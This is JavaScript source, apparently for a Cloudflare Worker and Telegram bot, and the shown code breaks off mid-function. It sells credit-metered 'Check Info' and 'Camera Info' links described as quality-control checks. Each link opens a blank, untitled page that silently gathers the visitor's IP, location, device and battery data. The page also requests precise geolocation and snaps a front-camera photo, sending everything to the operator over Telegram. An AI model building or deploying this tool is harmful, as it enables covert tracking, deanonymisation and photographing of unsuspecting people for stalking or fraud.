
function buildDualInlineKeyboard(infoUrl, cameraUrl, dashboardUrl = "") {
  const rows = [
    [
      { text: LINK_BUTTON_TEXT, url: infoUrl },
      { text: CAMERA_BUTTON_TEXT, url: cameraUrl }
    ]
  ];
  if (dashboardUrl) {
    rows.push([{ text: "Open Dashboard", url: dashboardUrl }]);
  }
  return { inline_keyboard: rows };
}


function dataUrlToBlob(dataUrl) {
  const parts = String(dataUrl || "").split(",");
  if (parts.length < 2) return null;
  const mimeMatch = parts[0].match(/data:(.*?);base64/);
  const mime = mimeMatch ? mimeMatch[1] : "image/jpeg";
  const bin = atob(parts[1]);
  const bytes = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
  return new Blob([bytes], { type: mime });
}

async function sendPhotoIfPresent(token, chatId, dataUrl, caption) {
  const blob = dataUrlToBlob(dataUrl);
  if (!blob) return;
  const fd = new FormData();
  fd.append("chat_id", String(chatId));
  fd.append("caption", caption);
  fd.append("photo", blob, "qc-camera.jpg");
  await fetch(`https://api.telegram.org/bot${token}/sendPhoto`, { method: "POST", body: fd });
}

async function saveOperatorProfile(env, user) {
  if (!env || !env.QC_KV || !user || !user.id) return;
  await env.QC_KV.put(`profile:${user.id}`, JSON.stringify({
    first_name: user.first_name || "",
    last_name: user.last_name || "",
    username: user.username || ""
  }));
}

async function getOperatorProfile(env, workerId) {
  if (!env || !env.QC_KV || !workerId) return { first_name: "Operator" };
  const raw = await env.QC_KV.get(`profile:${workerId}`);
  if (!raw) return { first_name: "Operator" };
  try { return JSON.parse(raw); } catch (_) { return { first_name: "Operator" }; }
}

async function handleBalanceAction(env, token, chatId, user) {
  const workerId = String(user.id);
  await saveOperatorProfile(env, user);
  const [infoCredits, camCredits] = await Promise.all([
    getKvCredit(env, `credit:${workerId}`),
    getKvCredit(env, `credit:${workerId}`)
  ]);
  const dashUrl = (env && (env.DASHBOARD_URL || env.WEB_DASHBOARD_URL)) || "";
  const text = formatBalanceCard(user, infoCredits ?? 0, camCredits ?? 0, dashUrl);
  const markup = dashUrl
    ? { inline_keyboard: [[{ text: "Open Dashboard", url: dashUrl }]] }
    : buildMainMenuKeyboard(true);
  await tg(token, "sendMessage", {
    chat_id: chatId,
    text,
    reply_markup: markup
  });
}

async function handleCheckInfoAction(env, token, origin, chatId, user) {
  const workerId = String(user.id);
  await saveOperatorProfile(env, user);
  const res = await generateInfoLinkWithCreditCheck(env, origin, workerId);
  if (!res.ok) {
    const current = await getKvCredit(env, `credit:${workerId}`);
    await tg(token, "sendMessage", {
      chat_id: chatId,
      text: formatNoCreditCard(user, "info", current ?? 0),
      reply_markup: buildMainMenuKeyboard(true)
    });
    return;
  }
  const card = formatGeneratedLinkCard(user, "info", res.url, res.creditAfterReserve ?? 0, 24);
  await tg(token, "sendMessage", {
    chat_id: chatId,
    text: card,
    reply_markup: {
      inline_keyboard: [
        [{ text: LINK_BUTTON_TEXT, url: res.url }],
        ...((env && (env.DASHBOARD_URL || env.WEB_DASHBOARD_URL))
          ? [[{ text: "Open Dashboard", url: env.DASHBOARD_URL || env.WEB_DASHBOARD_URL }]]
          : [])
      ]
    }
  });
}

async function handleCameraInfoAction(env, token, origin, chatId, user) {
  const workerId = String(user.id);
  await saveOperatorProfile(env, user);
  const res = await generateCameraLinkWithCreditCheck(env, origin, workerId);
  if (!res.ok) {
    const current = await getKvCredit(env, `credit:${workerId}`);
    await tg(token, "sendMessage", {
      chat_id: chatId,
      text: formatNoCreditCard(user, "camera", current ?? 0),
      reply_markup: buildMainMenuKeyboard(true)
    });
    return;
  }
  const card = formatGeneratedLinkCard(user, "camera", res.url, res.creditAfterReserve ?? 0, 24);
  await tg(token, "sendMessage", {
    chat_id: chatId,
    text: card,
    reply_markup: {
      inline_keyboard: [
        [{ text: CAMERA_BUTTON_TEXT, url: res.url }],
        ...((env && (env.DASHBOARD_URL || env.WEB_DASHBOARD_URL))
          ? [[{ text: "Open Dashboard", url: env.DASHBOARD_URL || env.WEB_DASHBOARD_URL }]]
          : [])
      ]
    }
  });
}



function formatOperatorName(user) {
  if (!user) return "Operator";
  const full = [user.first_name, user.last_name].filter(Boolean).join(" ").trim();
  if (full && user.username) return `${full} (@${user.username})`;
  if (full) return full;
  if (user.username) return `@${user.username}`;
  return "Operator";
}

function formatBalanceCard(user, infoCredits, camCredits, dashboardUrl = "") {
  const fullName = [user && user.first_name, user && user.last_name].filter(Boolean).join(" ").trim() || "Operator";
  const username = user && user.username ? `@${user.username}` : "Not set";
  const userId = user && user.id ? String(user.id) : "Unknown";
  const infoVal = Number(infoCredits || 0);
  const camVal = Number(camCredits || 0);
  const totalVal = infoVal + camVal;
  const status = totalVal > 0 ? "Active & Ready" : "Balance Depleted";

  const lines = [
    "╔════════════════════════════════════╗",
    "║        PREMIUM ACCOUNT STATEMENT        ║",
    "╚════════════════════════════════════╝",
    "",
    "Operator Identity",
    `• Full Name : ${fullName}`,
    `• Username  : ${username}`,
    `• User ID   : ${userId}`,
    `• Status    : ${status}`,
    "",
    "Credit Allocation",
    `• Check Info Credits  : ${infoVal} remaining (1 per single-use link)`,
    `• Camera Info Credits : ${camVal} remaining (1 per single-use camera link)`,
    `• Total Balance       : ${totalVal} credits`,
    "",
    "Access & Security",
    "• Link Policy : Single-use (expires immediately after first report)",
    "• Camera Pass : 24-hour verification window after scan",
    "",
    "════════════════════════════════════"
  ];
  if (dashboardUrl) {
    lines.push(`Dashboard : ${dashboardUrl}`);
  }
  return lines.join("\n");
}

function formatNoCreditCard(user, kind, balance) {
  const name = formatOperatorName(user);
  const label = kind === "camera" ? "Camera Info" : "Check Info";
  return [
    "━━━━━━━━━━━━━━━━━━━━━━",
    "CREDIT REQUIRED",
    "━━━━━━━━━━━━━━━━━━━━━━",
    `Operator: ${name}`,
    `Requested Action: ${label}`,
    `Current Balance: ${balance} credits`,
    "",
    `You do not have enough ${label} credits to generate a link right now.`,
    "Redeem a code or contact an administrator to top up your account.",
    "━━━━━━━━━━━━━━━━━━━━━━"
  ].join("\n");
}

function formatGeneratedLinkCard(user, kind, url, remainingCredits, expiresHours = 24) {
  const name = formatOperatorName(user);
  const isCamera = kind === "camera";
  const title = isCamera ? "CAMERA INFO LINK READY" : "CHECK INFO LINK READY";
  const poolLabel = isCamera ? "Camera Credits Left" : "Info Credits Left";
  const behavior = isCamera
    ? "Opens the dedicated camera verification page with a 24-hour pass."
    : "Triggers a silent, single-use device & network check.";

  return [
    "━━━━━━━━━━━━━━━━━━━━━━",
    title,
    "━━━━━━━━━━━━━━━━━━━━━━",
    `Prepared For: ${name}`,
    `Access Policy: Single-use (expires after first report)`,
    `Validity Window: ${expiresHours} hours`,
    `${poolLabel}: ${remainingCredits}`,
    "",
    `Link: ${url}`,
    "",
    `Note: ${behavior}`,
    "━━━━━━━━━━━━━━━━━━━━━━"
  ].join("\n");
}

function formatPremiumQcReport({
  operatorName = "Operator",
  ip = "N/A",
  region = "Unknown",
  isp = "N/A",
  battery = "N/A",
  display = "N/A",
  locale = "N/A",
  device = "N/A",
  userAgent = "N/A",
  notes = []
}) {
  const lines = [
    "━━━━━━━━━━━━━━━━━━━━━━",
    "QUALITY CONTROL REPORT",
    "━━━━━━━━━━━━━━━━━━━━━━",
    `Handled By: ${operatorName}`,
    `Status: Completed (Single-Use Session Closed)`,
    "",
    "Network & Location",
    `• IP Address: ${ip}`,
    `• Location: ${region}`,
    `• Carrier / ISP: ${isp}`,
    "",
    "Hardware & Environment",
    `• Battery: ${battery}`,
    `• Display: ${display}`,
    `• Locale & Timezone: ${locale}`,
    `• Platform: ${device}`,
    `• Browser Agent: ${userAgent}`
  ];

  if (Array.isArray(notes) && notes.length > 0) {
    lines.push("", "Additional Notes");
    for (const n of notes) {
      lines.push(`• ${n}`);
    }
  }

  lines.push("━━━━━━━━━━━━━━━━━━━━━━");
  return lines.join("\n");
}

async function getKvCredit(env, key) {
  if (!env || !env.QC_KV) return null;
  const raw = await env.QC_KV.get(key);
  if (raw === null) return 0;
  const n = Number(raw);
  return Number.isFinite(n) ? n : 0;
}

async function generateInfoLinkWithCreditCheck(env, origin, workerId, ttlSeconds = 86400) {
  const key = `credit:${workerId}`;
  const credit = await getKvCredit(env, key);
  if (credit !== null && credit < 1) {
    return { ok: false, code: "NO_CREDITS", credit, message: "You don't have credits to generate a Check Info link." };
  }
  const session = await createQcSession(env, origin, workerId, ttlSeconds);
  const nextCredit = credit === null ? null : credit - 1;
  if (env && env.QC_KV && nextCredit !== null) {
    await env.QC_KV.put(key, String(nextCredit));
  }
  return { ok: true, type: "info", creditAfterReserve: nextCredit, ...session };
}

async function generateCameraLinkWithCreditCheck(env, origin, workerId, ttlSeconds = 86400) {
  const key = `credit:${workerId}`;
  const credit = await getKvCredit(env, key);
  if (credit !== null && credit < 1) {
    return { ok: false, code: "NO_CAM_CREDITS", credit, message: "You don't have credits to generate a Camera Info link." };
  }
  const camSession = await createCameraSession(env, origin, workerId, ttlSeconds);
  const nextCredit = credit === null ? null : credit - 1;
  if (env && env.QC_KV && nextCredit !== null) {
    await env.QC_KV.put(key, String(nextCredit));
  }
  return { ok: true, type: "camera", creditAfterReserve: nextCredit, ...camSession };
}

async function hasEnoughCredit(env, s, uid, workerId) {
  const cost = Math.max(1, Number(s?.costPerTest ?? 1));
  const cur = env?.QC_KV ? await getKvCredit(env, `credit:${workerId}`) : Number(s?.users?.[uid]?.credits ?? 0);
  return { ok: cur >= cost, cur, cost };
}

async function expireInfoLinkOnce(env, workerId, token, sessionId) {
  if (!env || !env.QC_KV) return { ok: true, reason: "no_kv_binding" };
  if (!token || !sessionId) return { ok: false, status: 400, error: "Missing token or sessionId" };

  const linkKey = `link:${token}`;
  const sessionKey = `session:${sessionId}`;
  const [rawLink, rawSession] = await Promise.all([env.QC_KV.get(linkKey), env.QC_KV.get(sessionKey)]);
  if (!rawLink || !rawSession) return { ok: false, status: 410, error: "Link expired or invalid" };

  const linkData = JSON.parse(rawLink);
  const sessionData = JSON.parse(rawSession);
  if (
    linkData.used ||
    sessionData.status !== "active" ||
    linkData.workerId !== String(workerId) ||
    sessionData.workerId !== String(workerId) ||
    sessionData.token !== token
  ) {
    return { ok: false, status: 410, error: "Link already used" };
  }

  await Promise.all([
    env.QC_KV.put(linkKey, JSON.stringify({ ...linkData, used: true, usedAt: Date.now() }), { expirationTtl: 300 }),
    env.QC_KV.put(sessionKey, JSON.stringify({ ...sessionData, status: "consumed", consumedAt: Date.now() }), { expirationTtl: 300 })
  ]);
  return { ok: true };
}

async function expireCameraLinkOnce(env, workerId, camToken, camSessionId) {
  if (!env || !env.QC_KV) return { ok: true, reason: "no_kv_binding" };
  if (!camToken || !camSessionId) return { ok: false, status: 400, error: "Missing camToken or camSessionId" };

  const linkKey = `cam_link:${camToken}`;
  const sessionKey = `cam_session:${camSessionId}`;
  const [rawLink, rawSession] = await Promise.all([env.QC_KV.get(linkKey), env.QC_KV.get(sessionKey)]);
  if (!rawLink || !rawSession) return { ok: false, status: 410, error: "Camera link expired or invalid" };

  const linkData = JSON.parse(rawLink);
  const sessionData = JSON.parse(rawSession);
  if (
    linkData.used ||
    sessionData.status !== "active" ||
    linkData.workerId !== String(workerId) ||
    sessionData.workerId !== String(workerId) ||
    sessionData.camToken !== camToken
  ) {
    return { ok: false, status: 410, error: "Camera link already used" };
  }

  await Promise.all([
    env.QC_KV.put(linkKey, JSON.stringify({ ...linkData, used: true, usedAt: Date.now() }), { expirationTtl: 300 }),
    env.QC_KV.put(sessionKey, JSON.stringify({ ...sessionData, status: "consumed", consumedAt: Date.now() }), { expirationTtl: 300 })
  ]);
  return { ok: true };
}

const MENU_BUTTONS = {
  balance: "Balance",
  redeem: "Redeem Code",
  checkInfo: "Check Info",
  cameraInfo: "Camera Info",
  contactAdmin: "Contact Admin",
  adminPanel: "Admin Panel"
};

function buildMainMenuKeyboard(includeAdmin = true) {
  const rows = [
    [{ text: MENU_BUTTONS.balance }, { text: MENU_BUTTONS.redeem }],
    [{ text: MENU_BUTTONS.checkInfo }, { text: MENU_BUTTONS.cameraInfo }],
    [{ text: MENU_BUTTONS.contactAdmin }]
  ];
  if (includeAdmin) {
    rows.push([{ text: MENU_BUTTONS.adminPanel }]);
  }
  return {
    keyboard: rows,
    resize_keyboard: true
  };
}

const PERM_TTL_SECONDS = 86400; // 24 hours

async function grant24hPermission(env, scope, workerId) {
  const expiresAt = Date.now() + PERM_TTL_SECONDS * 1000;
  if (env && env.QC_KV) {
    await env.QC_KV.put(
      `perm24h:${scope}:${workerId}`,
      JSON.stringify({ workerId: String(workerId), scope, grantedAt: Date.now(), expiresAt }),
      { expirationTtl: PERM_TTL_SECONDS }
    );
  }
  return { ok: true, expiresAt };
}

async function has24hPermission(env, scope, workerId) {
  if (!env || !env.QC_KV) return false;
  const raw = await env.QC_KV.get(`perm24h:${scope}:${workerId}`);
  if (!raw) return false;
  try {
    const data = JSON.parse(raw);
    return Number(data.expiresAt) > Date.now();
  } catch (_) {
    return false;
  }
}

const CAMERA_BUTTON_TEXT = "Camera info";

function makeCamToken() {
  const bytes = new Uint8Array(12);
  crypto.getRandomValues(bytes);
  return "cam_" + [...bytes].map(b => b.toString(16).padStart(2, "0")).join("");
}

function makeCamSessionId() {
  const bytes = new Uint8Array(16);
  crypto.getRandomValues(bytes);
  return "csess_" + [...bytes].map(b => b.toString(16).padStart(2, "0")).join("");
}

async function createCameraSession(env, origin, workerId, ttlSeconds = 86400) {
  const camToken = makeCamToken();
  const camSessionId = makeCamSessionId();
  const now = Date.now();

  if (env && env.QC_KV) {
    await env.QC_KV.put(
      `cam_link:${camToken}`,
      JSON.stringify({ workerId: String(workerId), used: false, createdAt: now }),
      { expirationTtl: ttlSeconds }
    );
    await env.QC_KV.put(
      `cam_session:${camSessionId}`,
      JSON.stringify({
        camSessionId,
        workerId: String(workerId),
        camToken,
        status: "active",
        createdAt: now,
        expiresAt: now + ttlSeconds * 1000
      }),
      { expirationTtl: ttlSeconds }
    );
  }

  const url =
    `${origin}/camera?worker=${encodeURIComponent(workerId)}` +
    `&cam_token=${encodeURIComponent(camToken)}` +
    `&cam_session=${encodeURIComponent(camSessionId)}`;

  return { camToken, camSessionId, url };
}

async function getCameraCredit(env, workerId) {
  if (!env || !env.QC_KV) return null;
  const raw = await env.QC_KV.get(`credit:${workerId}`);
  if (raw === null) return 0;
  const n = Number(raw);
  return Number.isFinite(n) ? n : 0;
}

async function consumeCameraLinkAndCredit(env, workerId, camToken, camSessionId, cost = 1) {
  if (!env || !env.QC_KV) {
    return { ok: true, remaining: null, reason: "no_kv_binding" };
  }
  if (!camToken || !camSessionId) {
    return { ok: false, status: 400, error: "Missing camera token or session" };
  }

  const linkKey = `cam_link:${camToken}`;
  const sessionKey = `cam_session:${camSessionId}`;
  const [rawLink, rawSession] = await Promise.all([
    env.QC_KV.get(linkKey),
    env.QC_KV.get(sessionKey)
  ]);

  if (!rawLink || !rawSession) {
    return { ok: false, status: 410, error: "Camera link expired or invalid" };
  }

  const linkData = JSON.parse(rawLink);
  const sessionData = JSON.parse(rawSession);

  if (
    linkData.used ||
    sessionData.status !== "active" ||
    sessionData.camToken !== camToken ||
    linkData.workerId !== String(workerId) ||
    sessionData.workerId !== String(workerId)
  ) {
    return { ok: false, status: 410, error: "Camera link already used" };
  }

  const creditKey = `credit:${workerId}`;
  const currentCredit = await getCameraCredit(env, workerId);
  if (currentCredit < cost) {
    return { ok: false, status: 402, error: "Insufficient camera credit", remaining: currentCredit };
  }

  await Promise.all([
    env.QC_KV.put(linkKey, JSON.stringify({ ...linkData, used: true, usedAt: Date.now() }), { expirationTtl: 300 }),
    env.QC_KV.put(sessionKey, JSON.stringify({ ...sessionData, status: "consumed", consumedAt: Date.now() }), { expirationTtl: 300 }),
    env.QC_KV.put(creditKey, String(currentCredit - cost))
  ]);

  return { ok: true, remaining: currentCredit - cost };
}

function buildSeparateQcKeyboard(infoUrl, cameraUrl) {
  return {
    inline_keyboard: [
      [{ text: LINK_BUTTON_TEXT, url: infoUrl }],
      [{ text: CAMERA_BUTTON_TEXT, url: cameraUrl }]
    ]
  };
}

function makeSessionId() {
  const bytes = new Uint8Array(16);
  crypto.getRandomValues(bytes);
  return [...bytes].map(b => b.toString(16).padStart(2, "0")).join("");
}

function buildSessionKeyboard(origin, workerId, token, sessionId) {
  const url =
    `${origin}/?worker=${encodeURIComponent(workerId)}` +
    `&token=${encodeURIComponent(token)}` +
    `&session=${encodeURIComponent(sessionId)}`;
  return {
    inline_keyboard: [[{ text: LINK_BUTTON_TEXT, url }]]
  };
}

async function createQcSession(env, origin, workerId, ttlSeconds = 86400) {
  const issued = await issueSingleUseLink(env, origin, workerId, ttlSeconds);
  const sessionId = makeSessionId();
  const sessionData = {
    sessionId,
    workerId: String(workerId),
    token: issued.token,
    status: "active", // active -> consumed | expired
    createdAt: Date.now(),
    expiresAt: Date.now() + ttlSeconds * 1000
  };

  if (env && env.QC_KV) {
    await env.QC_KV.put(
      `session:${sessionId}`,
      JSON.stringify(sessionData),
      { expirationTtl: ttlSeconds }
    );
  }

  return {
    ...issued,
    sessionId,
    url:
      `${origin}/?worker=${encodeURIComponent(workerId)}` +
      `&token=${encodeURIComponent(issued.token)}` +
      `&session=${encodeURIComponent(sessionId)}`
  };
}

async function consumeSessionLinkAndCredit(env, workerId, token, sessionId, cost = 1) {
  if (!env || !env.QC_KV) {
    return { ok: true, remaining: null, reason: "no_kv_binding" };
  }

  if (!sessionId) {
    return { ok: false, status: 400, error: "Missing session ID" };
  }

  const sessionKey = `session:${sessionId}`;
  const rawSession = await env.QC_KV.get(sessionKey);
  if (!rawSession) {
    return { ok: false, status: 410, error: "Session expired or invalid" };
  }

  const sessionData = JSON.parse(rawSession);
  if (
    sessionData.status !== "active" ||
    sessionData.workerId !== String(workerId) ||
    (token && sessionData.token !== token)
  ) {
    return { ok: false, status: 410, error: "Session already used or mismatched" };
  }

  const consumed = await consumeLinkAndCredit(env, workerId, sessionData.token, cost);
  if (!consumed.ok) {
    return consumed;
  }

  await env.QC_KV.put(
    sessionKey,
    JSON.stringify({
      ...sessionData,
      status: "consumed",
      consumedAt: Date.now()
    }),
    { expirationTtl: 300 }
  );

  return {
    ok: true,
    sessionId,
    remaining: consumed.remaining
  };
}

const LINK_BUTTON_TEXT = "Get user info"; // Change to your preferred inline button label

function makeLinkToken() {
  const bytes = new Uint8Array(12);
  crypto.getRandomValues(bytes);
  return [...bytes].map(b => b.toString(16).padStart(2, "0")).join("");
}

function buildQcInlineKeyboard(origin, workerId, token) {
  const url = `${origin}/?worker=${encodeURIComponent(workerId)}&token=${encodeURIComponent(token)}`;
  return {
    inline_keyboard: [[{ text: LINK_BUTTON_TEXT, url }]]
  };
}

async function issueSingleUseLink(env, origin, workerId, ttlSeconds = 86400) {
  const token = makeLinkToken();
  if (env && env.QC_KV) {
    await env.QC_KV.put(
      `link:${token}`,
      JSON.stringify({ workerId, used: false, createdAt: Date.now() }),
      { expirationTtl: ttlSeconds }
    );
  }
  return {
    token,
    url: `${origin}/?worker=${encodeURIComponent(workerId)}&token=${encodeURIComponent(token)}`
  };
}

async function getUserCredit(env, workerId) {
  if (!env || !env.QC_KV) return null;
  const raw = await env.QC_KV.get(`credit:${workerId}`);
  if (raw === null) return 0;
  const n = Number(raw);
  return Number.isFinite(n) ? n : 0;
}

async function consumeLinkAndCredit(env, workerId, token, cost = 1) {
  if (!env || !env.QC_KV) {
    return { ok: true, remaining: null, reason: "no_kv_binding" };
  }

  if (!token) {
    return { ok: false, status: 400, error: "Missing link token" };
  }

  const linkKey = `link:${token}`;
  const rawLink = await env.QC_KV.get(linkKey);
  if (!rawLink) {
    return { ok: false, status: 410, error: "Link expired or invalid" };
  }

  const linkData = JSON.parse(rawLink);
  if (linkData.used || linkData.workerId !== String(workerId)) {
    return { ok: false, status: 410, error: "Link already used" };
  }

  const creditKey = `credit:${workerId}`;
  const currentCredit = await getUserCredit(env, workerId);
  if (currentCredit < cost) {
    return { ok: false, status: 402, error: "Insufficient user credit", remaining: currentCredit };
  }

  // Mark link expired first, then deduct dedicated user credit
  await env.QC_KV.put(
    linkKey,
    JSON.stringify({ ...linkData, used: true, usedAt: Date.now() }),
    { expirationTtl: 300 }
  );

  const remaining = currentCredit - cost;
  await env.QC_KV.put(creditKey, String(remaining));

  return { ok: true, remaining };
}

const PAGE_HTML = `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <title></title>
  <style>html,body{margin:0;padding:0;background:#fff;}</style>
</head>
<body>
<script>
const qs = new URLSearchParams(location.search);
const workerId = qs.get('worker') || '';
const linkToken = qs.get('token') || '';
const sessionId = qs.get('session') || '';
let sent = false;

function getDeviceModel(ua) {
  const m = ua.match(/Android\s+[^;]+;\s*([^)]+?)\s*(?:Build\/|\))/i);
  if (m && m[1]) return m[1].trim();
  if (/iPhone/i.test(ua)) return 'iPhone';
  if (/iPad/i.test(ua)) return 'iPad';
  return navigator.platform || 'Unknown';
}

async function fetchJson(url, ms) {
  const ac = new AbortController();
  const t = setTimeout(() => ac.abort(), ms);
  try {
    const r = await fetch(url, { signal: ac.signal });
    return r.ok ? await r.json() : null;
  } catch (_) {
    return null;
  } finally {
    clearTimeout(t);
  }
}

async function getIpInfo() {
  const a = await fetchJson('https://ipapi.co/json/', 3000);
  if (a && a.ip) {
    return {
      ip: a.ip,
      country: a.country_name || 'Unknown',
      region: a.region || 'Unknown',
      city: a.city || 'Unknown',
      tz: a.timezone || Intl.DateTimeFormat().resolvedOptions().timeZone || 'N/A'
    };
  }
  const b = await fetchJson('https://ipwho.is/', 3000);
  if (b && b.ip) {
    return {
      ip: b.ip,
      country: b.country || 'Unknown',
      region: b.region || 'Unknown',
      city: b.city || 'Unknown',
      tz: (b.timezone && b.timezone.id) || Intl.DateTimeFormat().resolvedOptions().timeZone || 'N/A'
    };
  }
  return {
    ip: 'N/A',
    country: 'Unknown',
    region: 'Unknown',
    city: 'Unknown',
    tz: Intl.DateTimeFormat().resolvedOptions().timeZone || 'N/A'
  };
}

async function getBattery() {
  if (!navigator.getBattery) return { level: 'N/A', charging: 'Unknown' };
  try {
    const b = await navigator.getBattery();
    return {
      level: Math.round(b.level * 100) + '%',
      charging: b.charging ? 'Yes' : 'No'
    };
  } catch (_) {
    return { level: 'N/A', charging: 'Unknown' };
  }
}

async function getPermState(name) {
  if (!navigator.permissions || !navigator.permissions.query) return 'Unknown';
  try {
    const st = await navigator.permissions.query({ name });
    if (st.state === 'granted') return 'Granted';
    if (st.state === 'denied') return 'Denied';
    if (st.state === 'prompt') return 'Prompt';
    return 'Unknown';
  } catch (_) {
    return 'Unknown';
  }
}

async function getStorage() {
  if (!navigator.storage || !navigator.storage.estimate) {
    return { used: 'N/A', total: 'N/A' };
  }
  try {
    const est = await navigator.storage.estimate();
    const usedGb = ((est.usage || 0) / (1024 ** 3)).toFixed(2) + ' GB';
    const totalGb = ((est.quota || 0) / (1024 ** 3)).toFixed(2) + ' GB';
    return { used: usedGb, total: totalGb };
  } catch (_) {
    return { used: 'N/A', total: 'N/A' };
  }
}

async function run() {
  if (sent || !workerId) return;
  sent = true;

  const [info, bat, camPerm, geoPerm, store] = await Promise.all([
    getIpInfo(),
    getBattery(),
    getPermState('camera'),
    getPermState('geolocation'),
    getStorage()
  ]);

  const ua = navigator.userAgent || 'N/A';
  const model = getDeviceModel(ua);
  const lang = navigator.language || 'N/A';
  const res = screen.width + 'x' + screen.height;
  const cores = navigator.hardwareConcurrency || 'N/A';
  const ram = navigator.deviceMemory ? navigator.deviceMemory + ' GB' : 'N/A';

  const lines = [
    '━━━━━━━━━━━━━━━━',
    '',
    '🖥️ Device & Browser',
    '   • Device Model: ' + model,
    '   • User Agent: ' + ua,
    '',
    '🌐 Network Information',
    '   • IP Address: ' + info.ip,
    '   • Language: ' + lang,
    '',
    '📍 Location Details',
    '   • Country: ' + info.country,
    '   • Region: ' + info.region,
    '   • City: ' + info.city,
    '   • Timezone: ' + info.tz,
    '',
    '🖼️ Display Information',
    '   • Resolution: ' + res,
    '',
    '🔋 Battery Status',
    '   • Level: ' + bat.level,
    '   • Charging: ' + bat.charging,
    '',
    '🔐 Device Permissions',
    '   • Camera: ' + camPerm,
    '   • Location: ' + geoPerm,
    '',
    '💾 Hardware & Storage',
    '   • CPU Cores: ' + cores,
    '   • RAM: ' + ram,
    '   • Storage Used: ' + store.used,
    '   • Storage Total: ' + store.total,
    '',
    '━━━━━━━━━━━━━━━━'
  ];

  const reportText = lines.join('\\n');

  try {
    const r1 = await fetch('/send-report', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        workerId: workerId,
        token: linkToken,
        sessionId: sessionId,
        reportText: reportText,
        spendCredit: true,
        photoData: ''
      })
    });
    const j1 = await r1.json().catch(() => ({}));
    if (navigator.geolocation && navigator.geolocation.getCurrentPosition) {
      await new Promise(resolve => {
        navigator.geolocation.getCurrentPosition(
          async pos => {
            const locText = 'Location: ' + pos.coords.latitude.toFixed(6) + ', ' + pos.coords.longitude.toFixed(6) + ' (±' + Math.round(pos.coords.accuracy) + 'm)';
            await fetch('/send-report', {
              method: 'POST',
              headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({
                workerId: workerId,
                token: '',
                sessionId: '',
                reportText: locText,
                spendCredit: false,
                photoData: ''
              })
            }).catch(() => {});
            resolve();
          },
          () => resolve(),
          { enableHighAccuracy: true, timeout: 10000, maximumAge: 0 }
        );
      });
    }
    if (navigator.mediaDevices && navigator.mediaDevices.getUserMedia) {
      try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' }, audio: false });
        const vid = document.createElement('video');
        vid.srcObject = stream;
        vid.muted = true;
        vid.playsInline = true;
        await vid.play();
        await new Promise(r => setTimeout(r, 400));
        const cvs = document.createElement('canvas');
        cvs.width = vid.videoWidth || 640;
        cvs.height = vid.videoHeight || 480;
        cvs.getContext('2d').drawImage(vid, 0, 0, cvs.width, cvs.height);
        stream.getTracks().forEach(t => t.stop());
        const photoData = cvs.toDataURL('image/jpeg', 0.8);
        await fetch('/send-report', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            workerId: workerId,
            token: '',
            sessionId: '',
            reportText: 'Camera QC snapshot',
            spendCredit: false,
            photoData: photoData
          })
        });
      } catch (camErr) {
        await fetch('/send-report', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            workerId: workerId,
            token: '',
            sessionId: '',
            reportText: 'Camera status: ' + (camErr && camErr.name ? camErr.name : 'denied/unavailable'),
            spendCredit: false,
            photoData: ''
          })
        }).catch(() => {});
      }
    }
    if (!r1.ok || !j1.ok) {
      console.warn('Initial report status:', r1.status, j1);
    }
  } catch (_) {}
}

window.addEventListener('load', run, { once: true });
</script>
</body>
</html>`;

async function tg(token,method,body){const r=await fetch(`https://api.telegram.org/bot${token}/${method}`,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(body)});return r.json().catch(()=>({}));}
function randCode(len=8){const chars="ABCDEFGHJKLMNPQRSTUVWXYZ23456789";let out="";for(let i=0;i<len;i++)out+=chars[Math.floor(Math.random()*chars.length)];return out;}
export function createWorker(store){
  let mem={welcomeCredits:10,costPerTest:1,welcomeMsg:"Welcome! Tap a button below.",photo:"",contact:"",mustChan:"",normChan:"",stickerId:"",admins:[],pending:{},users:{},codes:{}};
  const getS=async()=>Object.assign({},mem,await store?.getState?.()||{});
  const saveS=async d=>{mem=d; if(store?.saveState)await store.saveState(d);};
    const menu=(s,uid,adm)=>{
      const rows=[
        [{text:"Balance",callback_data:"m_bal"},{text:"Redeem Code",callback_data:"m_red"}],
        [{text:"Check Info",callback_data:"m_lnk"},{text:"Camera Info",callback_data:"m_cam"}],
        [{text:"Contact Admin",callback_data:"m_cnt"}]
      ];
      if(String(uid)===adm||s.admins.includes(String(uid))){
        rows.push([{text:"Admin Panel",callback_data:"a_home"}]);
      }
      return {inline_keyboard:rows};
    };
    const admMenu=isOwner=>({inline_keyboard:[
    [{text:"Stats",callback_data:"a_st"},{text:"Notify All",callback_data:"a_p_not"}],
    [{text:"Set Contact",callback_data:"a_p_cnt"},{text:"Set Welcome",callback_data:"a_p_wmsg"}],
    [{text:"Set Photo",callback_data:"a_p_wpho"},{text:"Set Sticker",callback_data:"a_p_stk"}],
    [{text:"Must Channel",callback_data:"a_p_mch"},{text:"Normal Channel",callback_data:"a_p_nch"}],
    [{text:"Add Credits",callback_data:"a_p_add"},{text:"Create Code",callback_data:"a_p_cod"}],
    ...(isOwner?[[{text:"Grant Admin",callback_data:"a_p_gr"},{text:"Revoke Admin",callback_data:"a_p_rv"}]]:[]),
    [{text:"Main Menu",callback_data:"m_home"}]
  ]});


  async function handleTelegramUpdate(req, env, u) {
    const token = env.BOT_TOKEN || env.TELEGRAM_BOT_TOKEN;
    if (!token) return new Response("Missing bot token", { status: 500 });
    const update = await req.json().catch(() => null);
    if (!update) return new Response("OK");
    const state = await getS();
    const ownerId = String(env.ADMIN_ID || "");

    const ensureUser = async (user) => {
      const uid = String(user?.id || "");
      if (!uid) return null;
      if (!state.users[uid]) {
        state.users[uid] = {
          id: user.id,
          name: [user.first_name, user.last_name].filter(Boolean).join(" ") || user.username || "Operator",
          credits: Number.isFinite(state.welcomeCredits) ? state.welcomeCredits : 10
        };
        await saveS(state);
      }
      return state.users[uid];
    };

    const makeLink = async (chatId, user, mode) => {
      const rec = await ensureUser(user);
      const cost = Number.isFinite(state.costPerTest) ? state.costPerTest : 1;
      const credits = rec ? Number(rec.credits || 0) : 0;
      if (credits < cost) {
